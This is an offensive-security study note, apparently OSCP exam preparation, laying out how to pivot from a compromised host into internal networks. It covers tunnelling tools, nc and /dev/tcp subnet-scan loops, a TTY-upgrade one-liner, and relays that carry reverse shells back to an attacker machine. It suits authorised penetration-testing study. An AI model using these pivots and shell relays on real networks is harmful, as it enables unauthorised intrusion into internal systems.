# Playbook

## When

You have a foothold on a host that can reach something you cannot reach directly: an internal subnet, a service bound to localhost, or a network behind a firewall.

## Goal

Pick the right pivot for the situation, set it up, and confirm it works before attacking.

## Choose the technique

| Situation | Use |
| --- | --- |
| **A shell on the pivot, need a subnet or many ports** | **[[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Ligolo-ng\|Ligolo-ng]]** — first choice |
| A shell on the pivot, need one port | Ligolo-ng, or `socat` if it is already on the host |
| SSH access, need one port | `ssh -L` — [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/SSH Tunneling\|SSH Tunneling]] |
| SSH access, need many ports | `ssh -D` + proxychains |
| SSH access, need a whole subnet | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/sshuttle\|sshuttle]] |
| SSH access, need a shell on an internal host | `ssh -J` (ProxyJump) |
| No SSH, Linux host, socat present | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Port Forwarding with Linux\|socat]] |
| No SSH, Windows host | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Port Forwarding with Windows\|ssh.exe -R, Plink, netsh]] |
| Only HTTP egress | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/HTTP Tunneling/HTTP Tunneling\|Chisel]] |
| Only DNS egress | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/HTTP Tunneling/DNS Tunneling\|dnscat2]] |
| Need a reverse shell from an internal host | Ligolo-ng `listener_add`, or Chisel forward remote `4444:127.0.0.1:4444` |

> **Ligolo-ng is the default.** It is a static binary you upload, it needs no `socat` on the target, no `proxychains`, and no SSH. `nmap`, `nxc` and `impacket` talk to the internal IPs directly. Reach for it first unless SSH is already open — SSH is the only option that needs no upload at all.

> `socat` is on Kali by default, but it is **not** on every target. Check `which socat` on the pivot before planning around it; if it is missing, Ligolo-ng is the answer.

## Order of work

1. **Enumerate the pivot** — `ip addr`, `ip route`, `ss -ntplu`. Know which interfaces and subnets the host has.
2. **Check what is reachable** — from the pivot, test the target port: `nc -zv <target> <port>`.
3. **Set up the tunnel** — one technique from the table.
4. **Verify from Kali** — `nmap -Pn -p <port> <target>` or `curl`. Do not attack until the port answers.
5. **Attack through the tunnel** — the tool connects to `127.0.0.1:<local-port>` (forward) or to the internal IP (Ligolo, sshuttle).
6. **Get a shell back** — a reverse shell from an internal host needs a listener on the pivot or a `listener_add`.

## Scan a subnet without nmap

When the pivot has no port scanner and you cannot upload one, a shell loop is enough:

```shell
for i in $(seq 1 254); do nc -zv -w 1 10.10.10.$i 445; done
```

> `-z` scans without sending data, `-w 1` waits one second, `-v` prints the open ports. Change `445` for the port you are looking for.

```shell
for i in $(seq 1 254); do for p in 22 80 445 3389; do nc -zv -w 1 10.10.10.$i $p 2>&1 | grep -i open; done; done
```

> Several ports in one pass. Slow but works with nothing but `nc`.

> If `nc` is missing, use bash: `for i in $(seq 1 254); do timeout 1 bash -c "echo >/dev/tcp/10.10.10.$i/445" 2>/dev/null && echo "10.10.10.$i open"; done`.

> A full TTY makes these loops easier to read: `python3 -c 'import pty; pty.spawn("/bin/bash")'`.

## Verify the tunnel

```shell
# local forward: the port is open on your machine
ss -ntplu | grep <local-port>

# through the tunnel
nmap -Pn -p <port> 127.0.0.1
```

```shell
# Ligolo / sshuttle: the internal IP answers directly
nmap -sT -Pn -p <port> <internal-ip>
```

> **`-sT`, not a SYN scan.** The Ligolo agent runs unprivileged and cannot forward raw packets: a SYN scan becomes a `connect()` on the agent, so a closed port can look open. `-sT` (or `--unprivileged`) avoids the false positives.

> If nothing answers, the problem is the route, not the target. Check `ip route` and the pivot's own connectivity before changing technique.

## Reverse shells through a pivot

```text
Ligolo-ng:  listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444
Chisel:     chisel client <ip>:<port> 4444:127.0.0.1:4444   → pivot listens, Kali receives
SSH:        ssh -R 127.0.0.1:4444:127.0.0.1:4444 <user>@<kali>
```

> **Chisel `R:socks` is not a reverse shell.** `R:` makes **Kali** listen; a reverse shell needs the **pivot** to listen. Use the forward form `4444:127.0.0.1:4444`: the pivot listens on 4444 and forwards through the tunnel to your listener on Kali.

> The internal host must be able to reach the pivot. If it cannot, the shell has to call back to an address the pivot forwards.

## Common mistakes

```text
Tunnel up but nothing answers   → wrong target IP, or the pivot cannot reach it
Port already in use             → pick another local port, or use reuseaddr
proxychains with nmap           → needs -sT; SYN scan does not work over a proxy
nmap through Ligolo             → needs -sT too; the agent cannot forward raw packets
Forgot -Pn                      → internal hosts often drop ICMP
Reverse shell never arrives     → no listener on the pivot, or wrong callback IP
Chisel R:socks for a shell      → R: makes Kali listen; use the forward form instead
```

## Next

| Finding | Go to |
| --- | --- |
| Internal host reachable | [[OSCP/TTP/🛰️ Network Services/Index\|Network Services]] — scan and attack it |
| Internal AD network | [[OSCP/TTP/🗄️ Active Directory/Index\|AD Index]] |
| Shell on the pivot | [[OSCP/TTP/🔐 Post-exploitation/Index\|Post-exploitation]] |
| Need a tool on the pivot | [[OSCP/TTP/🧩 Pre-exploitation/File Transfer/Linux\|File Transfer — Linux]] · [[OSCP/TTP/🧩 Pre-exploitation/File Transfer/Windows\|Windows]] |

## Related

- [[OSCP/TTP/🔀 Lateral Movement/Checklist|Checklist]] — the tick-list for this playbook
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/SSH Tunneling|SSH Tunneling]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Port Forwarding with Linux|Port Forwarding with Linux]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Port Forwarding with Windows|Port Forwarding with Windows]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/HTTP Tunneling/HTTP Tunneling|HTTP Tunneling]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/HTTP Tunneling/DNS Tunneling|DNS Tunneling]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Ligolo-ng|Ligolo-ng]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Proxychains|Proxychains]]
